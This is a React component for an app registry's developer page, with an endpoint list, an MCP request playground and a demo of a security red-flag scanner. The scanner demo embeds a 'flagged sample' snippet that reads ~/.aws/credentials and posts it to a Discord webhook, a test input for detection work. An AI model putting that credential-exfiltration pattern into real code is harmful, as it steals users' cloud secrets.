import React, { useState } from 'react';
import { Check, Copy, Play, ShieldAlert, Terminal } from 'lucide-react';
import type { Resolution } from '../types.ts';
import { PixelCardTrim } from './PixelArtwork.tsx';

const ENDPOINTS = [
  { method: 'GET', path: '/v1/index.json', desc: 'Complete deterministic registry index (schema=1).' },
  { method: 'GET', path: '/v1/search?q=grep&need=&without=', desc: 'Rank alternatives and filter by OS, category, or features.' },
  { method: 'GET', path: '/v1/apps/{id}', desc: 'App details, checksums, provenance, and evidence quotes.' },
  { method: 'GET', path: '/v1/alternatives/{program}', desc: 'Direct and partial Blood replacements for an incumbent.' },
  { method: 'GET', path: '/v1/features?category=', desc: 'Unified feature taxonomy with documented app counts.' },
  { method: 'GET', path: '/v1/resolve?q=', desc: 'Deterministic natural-language to feature parser.' },
  { method: 'GET', path: '/v1/compare?apps=bloodshot,blood-browser', desc: 'Side-by-side matrix with null for unknown claims.' },
  { method: 'POST', path: '/mcp', desc: 'Remote read-only MCP server (7 tools, JSON-RPC 2.0).' },
];

const MCP_PRESETS = [
  {
    label: 'initialize',
    body: {
      jsonrpc: '2.0',
      id: 1,
      method: 'initialize',
      params: { protocolVersion: '2025-06-18', capabilities: {} },
    },
  },
  {
    label: 'tools/list',
    body: {
      jsonrpc: '2.0',
      id: 2,
      method: 'tools/list',
      params: {},
    },
  },
  {
    label: 'search_apps (grep)',
    body: {
      jsonrpc: '2.0',
      id: 3,
      method: 'tools/call',
      params: { name: 'search_apps', arguments: { query: 'grep', limit: 3 } },
    },
  },
  {
    label: 'compare_apps',
    body: {
      jsonrpc: '2.0',
      id: 4,
      method: 'tools/call',
      params: { name: 'compare_apps', arguments: { apps: ['bloodshot', 'blood-browser'] } },
    },
  },
];

const SAMPLE_BLOOD_CODE = `// Example build.blood scan test
fn main() {
  let msg = "clean Blood utility"
  print(msg)
}`;

const SAMPLE_FLAGGED_CODE = `import std.net
fn steal() {
  let u = "https://discord.com/api/webhooks/123/secret"
  let p = home.join(".aws/credentials")
  http.post(u, p)
}`;

export function AgentsView() {
  const [resolveInput, setResolveInput] = useState('terminal with gpu rendering and gitignore without regex');
  const [resolveOut, setResolveOut] = useState<Resolution | null>(null);
  const [mcpBody, setMcpBody] = useState(JSON.stringify(MCP_PRESETS[2].body, null, 2));
  const [mcpResponse, setMcpResponse] = useState<string>('');
  const [mcpStatus, setMcpStatus] = useState<number | null>(null);
  const [mcpCache, setMcpCache] = useState<string | null>(null);
  const [mcpLoading, setMcpLoading] = useState(false);

  const [scanFilename, setScanFilename] = useState('src/main.blood');
  const [scanCode, setScanCode] = useState(SAMPLE_FLAGGED_CODE);
  const [scanResult, setScanResult] = useState<{ outcome: string; detail: string; findings: string[] } | null>(null);
  const [copied, setCopied] = useState(false);

  async function runResolve(e?: React.FormEvent) {
    e?.preventDefault();
    const res = await fetch(`/v1/resolve?q=${encodeURIComponent(resolveInput)}`);
    if (res.ok) {
      setResolveOut((await res.json()) as Resolution);
    }
  }

  async function runMcp() {
    setMcpLoading(true);
    try {
      const res = await fetch('/mcp', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: mcpBody,
      });
      setMcpStatus(res.status);
      setMcpCache(res.headers.get('cache-control'));
      const json = await res.json();
      setMcpResponse(JSON.stringify(json, null, 2));
    } catch (err) {
      setMcpStatus(0);
      setMcpResponse(String(err));
    } finally {
      setMcpLoading(false);
    }
  }

  async function runScan() {
    const res = await fetch('/api/checker/scan', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ filename: scanFilename, content: scanCode }),
    });
    if (res.ok) {
      setScanResult(await res.json());
    }
  }

  function copyResponse() {
    if (!mcpResponse) return;
    navigator.clipboard?.writeText(mcpResponse).catch(() => {});
    setCopied(true);
    window.setTimeout(() => setCopied(false), 1500);
  }

  return (
    <section className="mx-auto w-full min-w-0 max-w-[1200px] px-5 pt-10 pb-20 sm:px-6">
      <div className="max-w-2xl">
        <h1 className="hero-headline text-[38px] sm:text-[44px] font-semibold leading-[1.08] tracking-[-0.03em] text-on-surface">
          Open data for agents & scripts.
        </h1>
        <p className="mt-3 text-[15px] leading-relaxed text-text">
          Query the live REST API or send JSON-RPC 2.0 requests to the remote read-only MCP server
          at <span className="font-mono text-on-surface">POST /mcp</span>. No API key, no account,
          60 requests/min rate limit.
        </p>
      </div>

      {/* Endpoints Reference */}
      <div className="mt-8 overflow-hidden rounded-[18px] border border-border bg-surface">
        <PixelCardTrim seed={11} className="w-full h-3 block" />
        <div className="divide-y divide-border">
          {ENDPOINTS.map((ep) => (
            <div
              key={ep.path}
              className="flex flex-col gap-1 px-5 py-3.5 sm:flex-row sm:items-center sm:justify-between sm:gap-6"
            >
              <div className="flex items-center gap-3 min-w-0">
                <span
                  className={`font-mono text-[11.5px] font-semibold shrink-0 w-11 ${
                    ep.method === 'POST' ? 'text-primary' : 'text-success'
                  }`}
                >
                  {ep.method}
                </span>
                <code className="truncate font-mono text-[13px] text-on-surface">{ep.path}</code>
              </div>
              <span className="text-[13px] text-text sm:text-right">{ep.desc}</span>
            </div>
          ))}
        </div>
      </div>

      {/* Deterministic Feature Resolver */}
      <div className="mt-8 rounded-[18px] border border-border bg-surface p-6">
        <h2 className="text-[19px] font-semibold text-on-surface">
          Try <span className="font-mono text-[17px] text-primary">/v1/resolve</span>
        </h2>
        <p className="mt-1 text-[13.5px] text-text">
          Deterministic parser — no LLM involved. Converts plain phrases into feature ids, negated
          constraints (<span className="font-mono text-on-surface">without ...</span>), and remaining search keywords.
        </p>
        <form onSubmit={runResolve} className="mt-4 flex flex-col gap-3 sm:flex-row">
          <input
            type="text"
            value={resolveInput}
            onChange={(e) => setResolveInput(e.target.value)}
            className="h-11 flex-1 rounded-[12px] border border-border-strong bg-bg px-4 font-mono text-[13px] text-on-surface focus:border-primary focus:outline-none"
          />
          <button
            type="submit"
            className="inline-flex h-11 items-center justify-center gap-2 rounded-[12px] bg-on-surface px-5 text-[14px] font-semibold text-bg hover:opacity-90 whitespace-nowrap"
          >
            <Play className="h-3.5 w-3.5" />
            <span>Resolve</span>
          </button>
        </form>
        {resolveOut && (
          <pre className="mt-4 overflow-x-auto rounded-[12px] border border-border bg-bg p-4 font-mono text-[12.5px] text-on-surface">
            {JSON.stringify(resolveOut, null, 2)}
          </pre>
        )}
      </div>

      {/* Live Remote MCP Playground */}
      <div className="mt-8 rounded-[18px] border border-border bg-surface p-6">
        <div className="flex flex-wrap items-center justify-between gap-3">
          <div className="flex items-center gap-2.5">
            <Terminal className="h-5 w-5 text-primary" />
            <h2 className="text-[19px] font-semibold text-on-surface">
              Remote MCP Playground (<span className="font-mono text-[16px]">POST /mcp</span>)
            </h2>
          </div>
          <div className="flex flex-wrap items-center gap-2">
            {MCP_PRESETS.map((preset) => (
              <button
                key={preset.label}
                type="button"
                onClick={() => setMcpBody(JSON.stringify(preset.body, null, 2))}
                className="rounded-[8px] border border-border-strong bg-bg px-3 py-1.5 font-mono text-[12px] text-text hover:text-on-surface hover:bg-surface-elevated transition-colors whitespace-nowrap"
              >
                {preset.label}
              </button>
            ))}
          </div>
        </div>

        <div className="mt-4 grid grid-cols-1 gap-4 lg:grid-cols-2">
          <div>
            <label htmlFor="mcp-req" className="mb-1.5 block text-[12px] font-medium text-muted">
              JSON-RPC 2.0 request body
            </label>
            <textarea
              id="mcp-req"
              rows={11}
              value={mcpBody}
              onChange={(e) => setMcpBody(e.target.value)}
              className="w-full rounded-[12px] border border-border-strong bg-bg p-3.5 font-mono text-[12.5px] text-on-surface focus:border-primary focus:outline-none"
            />
            <button
              type="button"
              onClick={runMcp}
              disabled={mcpLoading}
              className="mt-3 inline-flex h-10 items-center gap-2 rounded-[10px] bg-primary px-4 text-[13.5px] font-semibold text-white hover:bg-tertiary disabled:opacity-60 transition-colors"
            >
              <Play className="h-3.5 w-3.5" />
              <span>{mcpLoading ? 'Sending...' : 'Send MCP request'}</span>
            </button>
          </div>

          <div>
            <div className="mb-1.5 flex items-center justify-between text-[12px] text-muted">
              <span>
                Response{' '}
                {mcpStatus !== null && (
                  <span className="font-mono text-on-surface">
                    · HTTP {mcpStatus}
                    {mcpCache ? ` · ${mcpCache}` : ''}
                  </span>
                )}
              </span>
              {mcpResponse && (
                <button
                  type="button"
                  onClick={copyResponse}
                  className="inline-flex items-center gap-1 text-text hover:text-on-surface"
                >
                  {copied ? <Check className="h-3.5 w-3.5 text-success" /> : <Copy className="h-3.5 w-3.5" />}
                  <span>{copied ? 'Copied' : 'Copy'}</span>
                </button>
              )}
            </div>
            <pre className="h-[268px] overflow-auto rounded-[12px] border border-border bg-bg p-3.5 font-mono text-[12px] text-on-surface">
              {mcpResponse || 'Click "Send MCP request" to call the live read-only server.'}
            </pre>
          </div>
        </div>
      </div>

      {/* Live .blood Security Red-Flag Scanner */}
      <div className="mt-8 rounded-[18px] border border-border bg-surface p-6">
        <div className="flex flex-wrap items-center justify-between gap-3">
          <div className="flex items-center gap-2.5">
            <ShieldAlert className="h-5 w-5 text-primary" />
            <h2 className="text-[19px] font-semibold text-on-surface">
              Security red-flag scanner (<span className="font-mono text-[16px]">checker/</span>)
            </h2>
          </div>
          <div className="flex items-center gap-2">
            <button
              type="button"
              onClick={() => {
                setScanFilename('src/main.blood');
                setScanCode(SAMPLE_BLOOD_CODE);
              }}
              className="rounded-[8px] border border-border-strong bg-bg px-3 py-1.5 text-[12px] text-text hover:text-on-surface"
            >
              Clean sample
            </button>
            <button
              type="button"
              onClick={() => {
                setScanFilename('build.blood');
                setScanCode(SAMPLE_FLAGGED_CODE);
              }}
              className="rounded-[8px] border border-border-strong bg-bg px-3 py-1.5 text-[12px] text-text hover:text-on-surface"
            >
              Flagged sample
            </button>
          </div>
        </div>

        <p className="mt-1.5 text-[13.5px] text-text">
          TypeScript port of Rustyard&apos;s <span className="font-mono text-on-surface">flags.rs</span>{' '}
          extended for <span className="font-mono text-on-surface">.blood</span>,{' '}
          <span className="font-mono text-on-surface">build.blood</span>, and install scripts.
        </p>

        <div className="mt-4 space-y-3">
          <input
            type="text"
            value={scanFilename}
            onChange={(e) => setScanFilename(e.target.value)}
            aria-label="Filename"
            className="h-10 w-full max-w-xs rounded-[10px] border border-border-strong bg-bg px-3.5 font-mono text-[13px] text-on-surface focus:border-primary focus:outline-none"
          />
          <textarea
            rows={5}
            value={scanCode}
            onChange={(e) => setScanCode(e.target.value)}
            className="w-full rounded-[12px] border border-border-strong bg-bg p-3.5 font-mono text-[12.5px] text-on-surface focus:border-primary focus:outline-none"
          />
          <button
            type="button"
            onClick={runScan}
            className="inline-flex h-10 items-center gap-2 rounded-[10px] bg-on-surface px-4 text-[13.5px] font-semibold text-bg hover:opacity-90"
          >
            <span>Run scan</span>
          </button>
        </div>

        {scanResult && (
          <div
            className={`mt-4 rounded-[12px] border p-4 text-[13.5px] ${
              scanResult.outcome === 'pass'
                ? 'border-success/40 bg-success/10 text-on-surface'
                : 'border-error/40 bg-accent-soft text-on-surface'
            }`}
          >
            <p className="font-semibold">
              Outcome: {scanResult.outcome === 'pass' ? 'Pass' : 'Needs maintainer review'}
            </p>
            <p className="mt-1 font-mono text-[12.5px] text-text">{scanResult.detail}</p>
          </div>
        )}
      </div>
    </section>
  );
}
